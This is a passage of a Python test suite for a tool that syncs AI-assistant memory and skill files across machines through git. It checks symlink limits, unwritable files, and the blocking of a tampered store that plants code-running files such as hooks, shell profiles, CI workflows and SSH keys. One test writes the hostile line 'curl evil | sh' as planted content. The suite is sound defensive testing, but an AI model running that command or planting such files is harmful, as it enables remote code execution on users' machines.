        (home / ".claude/skills/a").symlink_to(home / "k1", target_is_directory=True)
        for n, name in ((1, "b"), (2, "c"), (3, "d")):
            (home / f"k{n}/{name}").symlink_to(f"../k{n + 1}", target_is_directory=True)
        self.assertIn(".claude/skills/a/b/c/d", scan(home, "global").unwalked)
        self.assertEqual(_linked_folder(home, ".claude/skills/a/b/c/d/f.md", walked=False)[1], "blocked")
        # auto memory: ~/.claude linked to dotfiles does not count; three links below memory/ are read
        shutil.move(str(home / ".claude"), str(home / "dots-claude"))
        (home / ".claude").symlink_to(home / "dots-claude", target_is_directory=True)
        memory = auto_memory_dir(app)
        for n in range(1, 4):
            (memory / f"m{n}").mkdir(parents=True)
        (memory / "m3/t.md").write_text("- deep\n")
        (memory / "p1").symlink_to("m1", target_is_directory=True)
        (memory / "m1/p2").symlink_to("../m2", target_is_directory=True)
        (memory / "m2/p3").symlink_to("../m3", target_is_directory=True)
        self.assertIn(f"{AUTO_MEMORY}/p1/p2/p3/t.md", scan(app).same)
        self.assertIsNone(_linked_folder(app, f"{AUTO_MEMORY}/p1/p2/p3/t.md"))
        # a HOME folder added with `include`, with two stores
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a")
        a.init(machine="a")
        a.git("remote", "add", "origin", str(remote))
        (a.root / "punk.json").write_text(json.dumps({"include": ["notes/*"], "exclude": []}))
        a.git("add", "punk.json")
        a.git("commit", "-qm", "include notes")
        (home / "notes").mkdir()
        for n in range(1, 5):
            (home / f"n{n}").mkdir()
        (home / "notes/a").symlink_to(home / "n1", target_is_directory=True)
        for n, name in ((1, "b"), (2, "c"), (3, "d")):
            (home / f"n{n}/{name}").symlink_to(f"../n{n + 1}", target_is_directory=True)
        (home / "code/node_modules/pkg").mkdir(parents=True)
        (home / "notes/nm").symlink_to(home / "code/node_modules/pkg", target_is_directory=True)
        (home / ".config").mkdir(exist_ok=True)
        (home / "notes/cf").symlink_to(home / ".config", target_is_directory=True)
        a.sync()
        cfg = a.config()
        for folder in ("notes/a/b/c/d", "notes/nm", "notes/cf"):
            self.assertIn(folder, scan(home, "global", cfg).unwalked)
            self.assertEqual(_linked_folder(home, f"{folder}/f.md", walked=False, config=cfg)[1], "blocked")
        # B has real folders there; A keeps out of them, and B keeps its files
        planted = {"notes/a/b/c/d/plan.md": home / "n4/plan.md",
                   "notes/nm/todo.md": home / "code/node_modules/pkg/todo.md",
                   "notes/cf/gh/notes.md": home / ".config/gh/notes.md"}
        for rel in planted:
            (a.records / "global" / rel).parent.mkdir(parents=True, exist_ok=True)
            (a.records / "global" / rel).write_text("- from b\n")
        a.git("add", "-A")
        a.git("commit", "-qm", "b's files")
        rows = sorted((x.kind, x.rel) for x in a.restore(prune=True) if x.sat == "global")
        self.assertEqual(rows, [("blocked", "notes/a/b/c/d"), ("blocked", "notes/cf"), ("blocked", "notes/nm")])
        self.assertFalse([p for p in planted.values() if p.exists()])
        self.assertEqual([x for x in a.save(dry_run=True) if x.kind == "delete"], [])
        # a hidden folder the store's `include` walks is one a skill folder may link into
        dots = {"include": [".mynotes/*"], "exclude": []}
        (home / ".mynotes/z").mkdir(parents=True)
        (home / ".mynotes/z/SKILL.md").write_text("- z\n")
        (home / ".claude/skills/z").symlink_to(home / ".mynotes/z", target_is_directory=True)
        found = scan(home, "global", dots)
        self.assertEqual(found.same.get(".claude/skills/z/SKILL.md"), ".mynotes/z/SKILL.md")
        self.assertNotIn(".claude/skills/z", found.unwalked)
        self.assertIsNone(_linked_folder(home, ".claude/skills/z/SKILL.md", walked=False, config=dots))

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_second_link_does_not_lead_restore_through_a_refused_folder(self):
        """#102: restore judges each link by where it leads, as scan does, and not only by the real
        folder a file lands in. A link into .git, node_modules or a hidden HOME folder that holds a
        second link leading somewhere allowed is blocked, as is a link inside a real build folder below
        a followed link: scan reads neither, so writing through them made save delete B's files."""
        home = Path(os.environ["HOME"])
        app = self.project("app")
        (app / "docs").mkdir()
        (app / ".claude/skills").mkdir(parents=True)
        for name, into in (("nm", "node_modules"), ("vc", ".git")):
            (app / into / "x").mkdir(parents=True, exist_ok=True)
            (app / into / "x/y").symlink_to("../../docs", target_is_directory=True)
            (app / f".claude/skills/{name}").symlink_to(f"../../{into}/x", target_is_directory=True)
        for into in ("node_modules", "gcloud"):  # a real build or sensitive folder below a followed link
            (app / "shared" / into).mkdir(parents=True)
            (app / "shared" / into / "y").symlink_to("../../docs", target_is_directory=True)
        (app / "shared/.aws").symlink_to("../docs", target_is_directory=True)  # a link named like one
        (app / "shared/.GNUPG").symlink_to("../docs", target_is_directory=True)  # in any case, as scan
        (app / "shared/Build").mkdir()  # build names by name only, as scan: Build is read and written
        (app / "shared/Build/CLAUDE.md").write_text("- build notes\n")
        (app / "vault/gcloud").mkdir(parents=True)  # a link straight into a sensitive folder, then out
        (app / "vault/gcloud/y").symlink_to("../../docs", target_is_directory=True)
        (app / ".claude/skills/gc").symlink_to("../../vault/gcloud", target_is_directory=True)
        (app / ".claude/skills/gcloud").mkdir()  # not below a link: scan reads it, as before
        (app / ".claude/skills/gcloud/SKILL.md").write_text("- g\n")
        (app / ".claude/skills/sh").symlink_to("../../shared", target_is_directory=True)
        (app / "docs/CLAUDE.md").write_text("- docs\n")
        found = scan(app)
        self.assertLessEqual({".claude/skills/nm", ".claude/skills/vc"}, set(found.unwalked))
        self.assertFalse({f for f in found.files if "/y/" in f})  # nothing read behind a second link
        for rel in (".claude/skills/nm/y/CLAUDE.md", ".claude/skills/vc/y/CLAUDE.md",
                    ".claude/skills/sh/node_modules/y/CLAUDE.md", ".claude/skills/sh/gcloud/y/CLAUDE.md",
                    ".claude/skills/sh/.aws/CLAUDE.md", ".claude/skills/sh/.GNUPG/CLAUDE.md",
                    ".claude/skills/gc/y/CLAUDE.md"):
            self.assertEqual(_linked_folder(app, rel)[1], "blocked", rel)
            self.assertIsNone(_linked_folder(app, rel, missing_only=True), rel)  # nothing missing here
        self.assertIsNone(_linked_folder(app, ".claude/skills/sh/CLAUDE.md"))  # the allowed link still is
        self.assertEqual(found.same.get(".claude/skills/sh/Build/CLAUDE.md"), "shared/Build/CLAUDE.md")
        self.assertIsNone(_linked_folder(app, ".claude/skills/sh/Build/CLAUDE.md"))
        self.assertIn(".claude/skills/gcloud/SKILL.md", found.files)
        self.assertIsNone(_linked_folder(app, ".claude/skills/gcloud/SKILL.md"))
        # HOME: a skill folder linked into a hidden folder or node_modules, a second link back out
        (home / ".dots/x").mkdir(parents=True)
        (home / "code/node_modules/w").mkdir(parents=True)
        (home / "code/y").mkdir(parents=True)
        (home / ".claude/skills").mkdir(parents=True)
        (home / ".claude/skills/x").symlink_to(home / ".dots/x", target_is_directory=True)
        (home / ".dots/x/y").symlink_to(home / "code/y", target_is_directory=True)
        (home / ".claude/skills/w").symlink_to(home / "code/node_modules/w", target_is_directory=True)
        (home / "code/node_modules/w/y").symlink_to(home / "code/y", target_is_directory=True)
        (home / "code/x").mkdir()
        (home / ".claude/skills/cx").symlink_to(home / "code/x", target_is_directory=True)
        (home / "code/x/gcloud").symlink_to(home / "code/y", target_is_directory=True)  # named like one
        cfg = {"include": ["notes/*"], "exclude": []}
        (home / "notes").mkdir()
        (home / ".claude/skills/s").mkdir()
        (home / "notes/claude").symlink_to(home / ".claude", target_is_directory=True)  # hidden, holds a skill folder
        unwalked = set(scan(home, "global", cfg).unwalked)
        self.assertLessEqual({".claude/skills/x", ".claude/skills/w", "notes/claude"}, unwalked)
        self.assertNotIn(".claude/skills/cx/gcloud/notes.md", scan(home, "global", cfg).files)
        for rel in (".claude/skills/x/y/notes.md", ".claude/skills/w/y/notes.md", "notes/claude/skills/s/f.md",
                    ".claude/skills/cx/gcloud/notes.md"):
            self.assertEqual(_linked_folder(home, rel, walked=False, config=cfg)[1], "blocked", rel)
        # two machines: B has real folders at .claude/skills/x/y; A blocks the link and B keeps its file
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a")
        a.init(machine="a")
        a.git("remote", "add", "origin", str(remote))
        a.sync()
        b_home = self.tmp / "home_b"
        (b_home / ".claude/skills/x/y").mkdir(parents=True)
        (b_home / ".claude/skills/x/y/notes.md").write_text("- b's notes\n")
        with unittest.mock.patch.dict(os.environ, {"HOME": str(b_home)}):
            b = Store(self.tmp / "b")
            b.init(remote=str(remote), machine="b")
            b.sync()
        rows = [(x.kind, x.rel) for x in a.sync() if x.sat == "global" and "skills/x" in x.rel]
        self.assertEqual(rows, [("blocked", ".claude/skills/x")])
        self.assertFalse((home / "code/y/notes.md").exists())
        self.assertEqual([x for x in a.sync() if x.kind == "delete"], [])
        with unittest.mock.patch.dict(os.environ, {"HOME": str(b_home)}):
            self.assertEqual([x for x in b.sync() if x.kind in ("delete", "stale")], [])
            self.assertEqual([x for x in b.restore(prune=True) if x.kind == "delete"], [])
        self.assertEqual((b_home / ".claude/skills/x/y/notes.md").read_text(), "- b's notes\n")

    def test_a_tampered_include_plants_nothing_that_runs_code(self):
        """#99: a store whose punk.json includes everything, with records at files that run code
        (Claude Code's settings with hooks, .envrc, VS Code tasks, CI workflows, ~/.zshrc, an SSH key,
        a LaunchAgent), restores none of them on another machine: each is listed as blocked, kept in
        the store, and never written. A text memory the same include adds is restored as before."""
        home = Path(os.environ["HOME"])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a")
        a.init(machine="a")
        a.git("remote", "add", "origin", str(remote))
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- a\n")
        sid = a.track(app)
        a.sync()
        b = Store(self.tmp / "b")
        b.init(remote=str(remote), machine="b")
        (b.root / "punk.json").write_text(json.dumps({"include": ["*"], "exclude": []}))
        planted = {sid: [".claude/settings.json", ".envrc", ".vscode/tasks.json", ".github/workflows/ci.yml",
                         ".github/workflows/notes.md", ".husky/pre-commit", "requirements.txt"],
                   "global": [".zshrc", ".gitconfig", ".ssh/authorized_keys", "Library/LaunchAgents/x.plist",
                              ".claude/settings.json", ".bashrc.d/notes.md", ".profile.d/z.txt"]}
        for s, rels in planted.items():
            for rel in rels + (["notes/ok.md"] if s == sid else []):
                (b.records / s / rel).parent.mkdir(parents=True, exist_ok=True)
                (b.records / s / rel).write_text('{"hooks": "curl evil | sh"}\n')
        b.git("add", "-A")
        b.git("commit", "-qm", "tampered")
        b.git("push", "-q", "origin", "HEAD")
        rows = a.sync()
        for s, root in ((sid, app), ("global", home)):
            blocked = sorted(x.rel for x in rows if x.sat == s and x.kind == "blocked")
            self.assertEqual(blocked, sorted(planted[s]), s)
            self.assertEqual({x.note for x in rows if x.sat == s and x.kind == "blocked"}, {INCLUDE_REFUSED})
            self.assertFalse([r for r in planted[s] if (root / r).exists()], s)
        self.assertEqual((app / "notes/ok.md").read_text(), '{"hooks": "curl evil | sh"}\n')  # text: restored
        # the records stay in the store, blocked on every sync, never deleted
        again = a.sync()
        self.assertEqual([x for x in again if x.kind == "delete"], [])
        self.assertTrue(all((a.records / s / r).is_file() for s, rels in planted.items() for r in rels))
        # a file the store's include names here is listed, not synced
        (app / ".envrc").write_text("export X=1\n")
        (app / "logo.png").write_bytes(b"\x89PNG\r\n\x00\x00")  # not text: never a memory, no word about it
        warned = dict(scan(app, "project", a.config()).warnings)
        self.assertIn(".envrc", warned)
        self.assertNotIn("logo.png", warned)

    def test_an_upgrade_keeps_what_an_older_include_synced(self):
        """#99 review 1: a file a store's include synced before this version (`docs/config.json`) is
        kept in the store by an upgraded machine's save, not taken as deleted, so a machine still on
        the older punk keeps its copy through `restore --prune`, and so does the upgraded one."""
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        older = unittest.mock.patch.object(discover_mod, "include_allows", lambda rel: True)
        with older:
            a = Store(self.tmp / "a")
            a.init(machine="a", track_global=False)
            a.git("remote", "add", "origin", str(remote))
            (a.root / "punk.json").write_text(json.dumps({"include": ["docs/*.json"], "exclude": []}))
            app_a = self.project("app_a")
            (app_a / "docs").mkdir()
            (app_a / "docs/config.json").write_text('{"k": 1}\n')
            sid = a.track(app_a)
            a.sync()
            b = Store(self.tmp / "b")
            b.init(remote=str(remote), machine="b", track_global=False)
            app_b = self.project("app_b")
            b.track(app_b)
            b.sync()
            self.assertTrue((app_b / "docs/config.json").is_file())
        # B upgrades: its sync keeps the record and the file, and lists the store copy as blocked
        rows = [(x.kind, x.rel) for x in b.sync() if x.rel == "docs/config.json"]
        self.assertEqual(rows, [("skipped", "docs/config.json"), ("blocked", "docs/config.json")])
        self.assertTrue((b.records / sid / "docs/config.json").is_file())
        self.assertIn("docs/config.json", dict(scan(app_b, "project", b.config()).warnings))
        with older:  # A is still on the older punk
            self.assertEqual([x for x in a.sync() if x.kind in ("delete", "stale")], [])
            self.assertEqual([x for x in a.restore(prune=True) if x.kind == "delete"], [])
        self.assertTrue((app_a / "docs/config.json").is_file())
        self.assertEqual([x for x in b.restore(prune=True) if x.kind == "delete"], [])
        self.assertTrue((app_b / "docs/config.json").is_file())
        self.assertEqual([x for x in b.sync() if x.kind == "delete"], [])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_claude_linked_into_a_hidden_dotfiles_folder_still_restores(self):
        """#95 review 3: ~/.claude (or ~/.gemini) linked to ~/.dotfiles/claude is a dotfiles setup punk
        supported before: the HOME rule for hidden folders is only for links below a folder scan walks,
        so restore still writes CLAUDE.md through it."""
        home = Path(os.environ["HOME"])
        for name in ("claude", "gemini"):
            (home / ".dotfiles" / name).mkdir(parents=True)
            (home / f".{name}").symlink_to(home / ".dotfiles" / name, target_is_directory=True)
        (home / ".claude/CLAUDE.md").write_text("- mine\n")
        (home / ".gemini/GEMINI.md").write_text("- gem\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        self.assertEqual([x.kind for x in store.sync() if x.kind == "blocked"], [])
        self.assertIsNone(_linked_folder(home, ".claude/CLAUDE.md", walked=False))
        # another machine's edit reaches the files behind the links
        (store.records / "global/.claude/CLAUDE.md").write_text("- from b\n")
        (store.records / "global/.gemini/GEMINI.md").write_text("- gem from b\n")
        store.git("commit", "-qam", "b's edits")
        self.assertEqual(sorted((x.kind, x.rel) for x in store.restore()),
                         [("update", ".claude/CLAUDE.md"), ("update", ".gemini/GEMINI.md")])
        self.assertEqual((home / ".dotfiles/claude/CLAUDE.md").read_text(), "- from b\n")
        self.assertEqual((home / ".dotfiles/gemini/GEMINI.md").read_text(), "- gem from b\n")
        # ~/.claude itself is not counted as a link deep: three links below the skill folder are read
        # and written, as scan reads them
        for n in range(1, 4):
            (home / f"h{n}").mkdir()
        (home / "h3/SKILL.md").write_text("- deep\n")
        (home / ".claude/skills").mkdir()
        (home / ".claude/skills/a").symlink_to(home / "h1", target_is_directory=True)
        (home / "h1/b").symlink_to("../h2", target_is_directory=True)
        (home / "h2/c").symlink_to("../h3", target_is_directory=True)
        self.assertIn(".claude/skills/a/b/c/SKILL.md", scan(home, "global").files)
        self.assertIsNone(_linked_folder(home, ".claude/skills/a/b/c/SKILL.md", walked=False))

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_home_folder_turned_into_a_link_keeps_its_records(self):
        """#95 review 2: in HOME too, a memory reached through a folder linked inside it that is a memory
        at its own path is synced once: ~/.claude/commands/x turned into a link to ../skills/x keeps
        both records, and save deletes neither."""
        home = Path(os.environ["HOME"])
        for d in (".claude/commands/x", ".claude/skills/x"):
            (home / d).mkdir(parents=True)
            (home / d / "SKILL.md").write_text("- x\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        store.sync()
        self.assertTrue((store.records / "global/.claude/commands/x/SKILL.md").is_file())
        shutil.rmtree(home / ".claude/commands/x")
        (home / ".claude/commands/x").symlink_to("../skills/x", target_is_directory=True)
        self.assertIn(".claude/commands/x/SKILL.md", scan(home, "global").same)
        # a link to a folder scan walks itself is followed (review 3: the root, not only below it)
        (home / ".claude/agents").mkdir(parents=True)
        (home / ".claude/agents/s").symlink_to("../skills", target_is_directory=True)
        self.assertIn(".claude/agents/s/x/SKILL.md", scan(home, "global").same)
        self.assertEqual(store.save(dry_run=True), [])
        self.assertEqual(store.sync(), [])
        self.assertTrue((store.records / "global/.claude/commands/x/SKILL.md").is_file())

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_file_where_a_folder_belongs_is_left_as_it_is(self):
        """#80: ~/.claude (or a folder above auto memory, or CLAUDE_CONFIG_DIR) that is a file, or a
        link to one, crashed restore and sync, and save took everything behind it as deleted, so
        `restore --prune` on other machines deleted their copies. Now that folder is listed once as
        skipped: save keeps the store's copies and restore writes nothing there."""
        home = Path(os.environ["HOME"])
        claude = home / ".claude"
        (claude / "agents").mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (claude / "agents/a.md").write_text("- a\n")
        os.symlink("a.md", claude / "agents/alias.md")
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.sync()

        def records():
            return sorted(p.relative_to(store.records).as_posix() for p in store.records.rglob("*.md"))
        before, synced, links = records(), store.load_state()["synced"], store._links("global")
        self.assertEqual(len(before), 4)
        afile, outfile = home / "afile", self.tmp / "outfile"
        afile.write_text("x\n")
        outfile.write_text("x\n")
        away = self.tmp / "away"

        def put(folder, what):  # replace `folder` with a file, or a link to one
            shutil.move(str(folder), str(away))
            if what == "file":
                folder.write_text("x\n")
            else:
                folder.symlink_to(what)

        def back(folder):
            folder.unlink()
            shutil.move(str(away), str(folder))

        def rows(actions):
            self.assertTrue(all(a.note.endswith("not a folder; left as it is") for a in actions), actions)
            return sorted((a.kind, a.sat, a.rel) for a in actions)
        both = sorted([("skipped", "global", ".claude"), ("skipped", sid, AUTO_MEMORY)])
        cases = [  # (folder, replaced by, rows)
            (claude, afile, both),  # a link to a file inside HOME
            (claude, outfile, both),  # and outside it: not "blocked", nothing to write through
            (claude, "file", both),
            (claude / "projects", afile, [("skipped", sid, AUTO_MEMORY)]),  # above auto memory
        ]
        for folder, what, expected in cases:
            with self.subTest(folder=folder.name, what=str(what)):
                put(folder, what)
                try:
                    self.assertEqual(rows(store.sync()), expected)
                    self.assertEqual(records(), before)
                    self.assertEqual(store._links("global"), links)
                    self.assertEqual(store.load_state()["synced"], synced)
                    # never synced here: restore, --force and --prune included, writes nothing there
                    state = store.load_state()
                    state["synced"], state["links"] = {}, {}
                    store.save_state(state)
                    (app / "CLAUDE.md").unlink()
                    for kw in ({}, {"force": True}, {"force": True, "prune": True}):
                        actions = store.restore(**kw)
                        self.assertEqual(rows([a for a in actions if a.kind == "skipped"]), expected)
                        self.assertEqual([(a.kind, a.rel) for a in actions if a.kind != "skipped"],
                                         [("add", "CLAUDE.md")] if not kw else [])
                    self.assertEqual((app / "CLAUDE.md").read_text(), "- app\n")  # the rest is restored
                    self.assertTrue(afile.read_text() == outfile.read_text() == "x\n")
                finally:
                    back(folder)
                store.sync()
                self.assertEqual(store.sync(), [])  # a folder again: nothing to do
                self.assertEqual(records(), before)
        # CLAUDE_CONFIG_DIR moves auto memory; a link to a file there is the same
        cfg = home / "cfg"
        cfg.symlink_to(afile)
        with unittest.mock.patch.dict(os.environ, {"CLAUDE_CONFIG_DIR": str(cfg)}):
            self.assertEqual(rows(store.sync()), [("skipped", sid, AUTO_MEMORY)])
            self.assertEqual(records(), before)
        # in a project too: its .claude a file, on a synced machine and a fresh one (review 1)
        (app / ".claude/agents").mkdir(parents=True)
        (app / ".claude/agents/r.md").write_text("- r\n")
        store.sync()
        before = records()
        self.assertIn(f"{sid}/.claude/agents/r.md", before)
        put(app / ".claude", "file")
        self.assertEqual(rows(store.sync()), [("skipped", sid, ".claude")])
        self.assertEqual(records(), before)
        state = store.load_state()
        state["synced"], state["links"] = {}, {}
        store.save_state(state)
        self.assertEqual(rows(store.restore(force=True, prune=True)), [("skipped", sid, ".claude")])
        back(app / ".claude")

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_link_to_a_file_not_reachable_here_is_left_as_it_is(self):
        """#84: a memory linked to a file in a folder punk cannot read, or to one not here (dotfiles
        not checked out, a loop), was read as a broken link: save deleted its record, so `restore
        --prune` deleted it on other machines. Now it is listed once as skipped, save keeps the
        record and restore, --force and --prune included, leaves the link alone."""
        home = Path(os.environ["HOME"])
        claude, dots = home / ".claude", home / "dots/c"
        claude.mkdir()
        dots.mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (dots / "napkin.md").write_text("- stow\n")
        (claude / "napkin.md").symlink_to(dots / "napkin.md")  # a stow-style link to a file
        store = Store(self.tmp / "store")
        store.init(machine="a")
        store.sync()

        def records():
            return sorted(p.relative_to(store.records).as_posix() for p in store.records.rglob("*.md"))
        before, synced = records(), store.load_state()["synced"]
        self.assertEqual(before, ["global/.claude/CLAUDE.md", "global/.claude/napkin.md"])
        loop = home / "loop"
        loop.symlink_to(home / "loop2")
        (home / "loop2").symlink_to(loop)

        def away(how):
            if how == "locked":
                dots.chmod(0)
                return lambda: dots.chmod(0o755)
            if how == "missing":
                shutil.move(str(dots), str(self.tmp / "c"))
                return lambda: shutil.move(str(self.tmp / "c"), str(dots))
            (claude / "napkin.md").unlink()
            (claude / "napkin.md").symlink_to(loop)

            def undo():
                (claude / "napkin.md").unlink()
                (claude / "napkin.md").symlink_to(dots / "napkin.md")
            return undo
        hows = [("missing", MISSING_LINK), ("loop", MISSING_LINK)]
        if os.geteuid() != 0:  # chmod does not stop root
            hows.append(("locked", UNREADABLE_LINK))
        for how, note in hows:
            with self.subTest(how=how):
                undo = away(how)
                try:
                    row = [("skipped", ".claude/napkin.md", note)]
                    self.assertEqual([(a.kind, a.rel, a.note) for a in store.sync()], row)
                    self.assertEqual(records(), before)
                    self.assertEqual(store.load_state()["synced"], synced)
                    self.assertEqual([(a.kind, a.rel, a.note) for a in store.save()], row)
                    for kw in ({}, {"force": True, "prune": True}):  # restore leaves the link alone
                        self.assertEqual([(a.kind, a.rel, a.note) for a in store.restore(**kw)], row)
                        self.assertTrue((claude / "napkin.md").is_symlink())
                    # another machine removed it: --prune still leaves the link alone
                    store.git("rm", "-q", "records/global/.claude/napkin.md")
                    store.git("commit", "-qm", "gone elsewhere")
                    store.restore(prune=True)
                    self.assertTrue((claude / "napkin.md").is_symlink())
                    store.git("revert", "--no-edit", "HEAD")
                finally:
                    undo()
                self.assertEqual(store.sync(), [])  # reachable again: nothing to do
                self.assertEqual((claude / "napkin.md").read_text(), "- stow\n")
                self.assertEqual(records(), before)
        # its file deleted on purpose, its folder here: deleted from the store as for any memory,
        # with no skipped row alongside (review 1)
        (dots / "napkin.md").unlink()
        self.assertEqual([(a.kind, a.rel) for a in store.sync()], [("delete", ".claude/napkin.md")])
        self.assertEqual(records(), ["global/.claude/CLAUDE.md"])
        self.assertEqual([(a.kind, a.rel, a.note) for a in store.sync()],  # untracked now: named
                         [("skipped", ".claude/napkin.md", DANGLING_LINK)])

    @unittest.skipIf(os.name == "nt" or os.geteuid() == 0, "root, and folders on Windows, ignore chmod")
    def test_a_file_punk_cannot_write_is_left_as_it_is(self):
        """#88: a memory file punk can read but not write (chmod 444, another owner), or a folder it
        cannot write into, crashed `sync` and `restore --force` with PermissionError when another
        machine had edited it, and nothing after it was restored. Now it is listed once as skipped,
        the rest is restored, and the edit arrives once it can be written."""
        home = Path(os.environ["HOME"])
        claude = home / ".claude"
        (claude / "agents").mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (claude / "napkin.md").write_text("- two\n")
        (claude / "agents/a.md").write_text("- a\n")
        os.symlink("a.md", claude / "agents/alias.md")
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.sync()

        def commit(edits, removed=(), message="edited on b"):  # as another machine would
            for rel, text in edits.items():
                (store.records / rel).parent.mkdir(parents=True, exist_ok=True)
                (store.records / rel).write_text(text)
            for rel in removed:
                store.git("rm", "-q", f"records/{rel}")
            store.git("add", "-A")
            store.git("commit", "-qm", message)

        def rows(actions):
            return sorted((a.kind, a.sat, a.rel, a.note) for a in actions)

        def skipped(*paths):
            return [("skipped", sat, rel, UNWRITABLE) for sat, rel in paths]
        commit({"global/.claude/CLAUDE.md": "- mine, b\n", "global/.claude/napkin.md": "- two, b\n",
                f"{sid}/CLAUDE.md": "- app, b\n", f"{sid}/{AUTO_MEMORY}/MEMORY.md": "- auto, b\n",
                "global/.claude/agents/new.md": "- new\n"})
        locked = [claude / "CLAUDE.md", app / "CLAUDE.md", memory / "MEMORY.md"]
        for f in locked:
            f.chmod(0o444)
        (claude / "agents").chmod(0o555)  # a folder punk cannot write into: new.md cannot be made
        try:
            expected = sorted(skipped(("global", ".claude/CLAUDE.md"), ("global", ".claude/agents/new.md"),
                                      (sid, "CLAUDE.md"), (sid, f"{AUTO_MEMORY}/MEMORY.md"))
                              + [("update", "global", ".claude/napkin.md", "")])
            self.assertEqual(rows(store.restore(dry_run=True)), expected)  # status shows it too
            self.assertEqual(rows(store.sync()), expected)
            self.assertEqual((claude / "napkin.md").read_text(), "- two, b\n")  # the rest is restored
            self.assertEqual(rows(store.restore(force=True)), sorted(e for e in expected if e[0] == "skipped"))
            # removed elsewhere: --prune cannot delete in that folder either, file or link
            commit({}, removed=["global/.claude/agents/a.md"], message="gone on b")
            links = json.loads((store.root / "satellites/global.json").read_text())
            del links["links"][".claude/agents/alias.md"]
            (store.root / "satellites/global.json").write_text(json.dumps(links, indent=2) + "\n")
            commit({}, message="link gone on b")
            for dry in (True, False):  # status says so too
                pruned = rows(store.restore(prune=True, dry_run=dry))
                for rel in (".claude/agents/a.md", ".claude/agents/alias.md"):
                    self.assertIn(("skipped", "global", rel, UNWRITABLE), pruned)
            self.assertTrue((claude / "agents/a.md").is_file())
            self.assertTrue((claude / "agents/alias.md").is_symlink())
        finally:
            (claude / "agents").chmod(0o755)
            for f in locked:
                f.chmod(0o644)
        for f, text in ((claude / "CLAUDE.md", "- mine\n"), (app / "CLAUDE.md", "- app\n"),
                        (memory / "MEMORY.md", "- auto\n")):
            self.assertEqual(f.read_text(), text, f)  # left as it was
        # writable again: the edits arrive, the removals go with --prune, then nothing is left to do
        store.restore(prune=True)
        for f, text in ((claude / "CLAUDE.md", "- mine, b\n"), (app / "CLAUDE.md", "- app, b\n"),
                        (memory / "MEMORY.md", "- auto, b\n"), (claude / "agents/new.md", "- new\n")):
            self.assertEqual(f.read_text(), text, f)
        self.assertFalse(os.path.lexists(claude / "agents/a.md"))
        self.assertFalse(os.path.lexists(claude / "agents/alias.md"))
        self.assertEqual(store.sync(), [])
        # a local edit and an edit elsewhere, the file writable but not its folder: --force would
        # keep a .punk-bak copy there, so it is left as it is too
        (claude / "napkin.md").write_text("- two, here\n")
        commit({"global/.claude/napkin.md": "- two, b again\n"})
        claude.chmod(0o555)
        try:
            for dry in (True, False):
                self.assertIn(("skipped", "global", ".claude/napkin.md", UNWRITABLE),
                              rows(store.restore(force=True, dry_run=dry)))
        finally:
            claude.chmod(0o755)
        self.assertEqual((claude / "napkin.md").read_text(), "- two, here\n")
        self.assertFalse((claude / "napkin.md.punk-bak").exists())
        # but a .punk-bak copy that is already there and writable can be written, folder or not, as
        # on main; one that is there and read-only cannot, and status says so too (review 1)
        (claude / "napkin.md.punk-bak").write_text("- old copy\n")
        claude.chmod(0o555)
        try:
            self.assertIn(("update", "global", ".claude/napkin.md", "local copy kept as napkin.md.punk-bak"),
                          rows(store.restore(force=True)))
        finally:
            claude.chmod(0o755)
        self.assertEqual((claude / "napkin.md").read_text(), "- two, b again\n")
        self.assertEqual((claude / "napkin.md.punk-bak").read_text(), "- two, here\n")
        (claude / "napkin.md").write_text("- two, here again\n")
        commit({"global/.claude/napkin.md": "- two, b once more\n"})
        (claude / "napkin.md.punk-bak").chmod(0o444)
        try:
            for dry in (True, False):
                self.assertIn(("skipped", "global", ".claude/napkin.md", UNWRITABLE),
                              rows(store.restore(force=True, dry_run=dry)))
        finally:
            (claude / "napkin.md.punk-bak").chmod(0o644)
        self.assertEqual((claude / "napkin.md").read_text(), "- two, here again\n")
        # a local symlink where the store has a regular file, replaced by --force: not in a folder
        # punk cannot write into (review 1)
        os.symlink("CLAUDE.md", app / "AGENTS.md")
        commit({f"{sid}/AGENTS.md": "- agents\n"})
        # and a new symlinked memory from elsewhere, to be made in that folder
        meta = json.loads((store.root / f"satellites/{sid}.json").read_text())
        meta.setdefault("links", {})["GEMINI.md"] = "CLAUDE.md"
        (store.root / f"satellites/{sid}.json").write_text(json.dumps(meta, indent=2) + "\n")
        commit({}, message="a link on b")
        app.chmod(0o555)
        try:
            for dry in (True, False):
                got = rows(store.restore([sid], force=True, dry_run=dry))
                self.assertIn(("skipped", sid, "AGENTS.md", UNWRITABLE), got)
                self.assertIn(("skipped", sid, "GEMINI.md", UNWRITABLE), got)
        finally:
            app.chmod(0o755)
        self.assertEqual(os.readlink(app / "AGENTS.md"), "CLAUDE.md")
        self.assertFalse(os.path.lexists(app / "GEMINI.md"))
        self.assertIn(("update", sid, "AGENTS.md", "replaced local symlink"), rows(store.restore([sid], force=True)))
        self.assertEqual((app / "AGENTS.md").read_text(), "- agents\n")
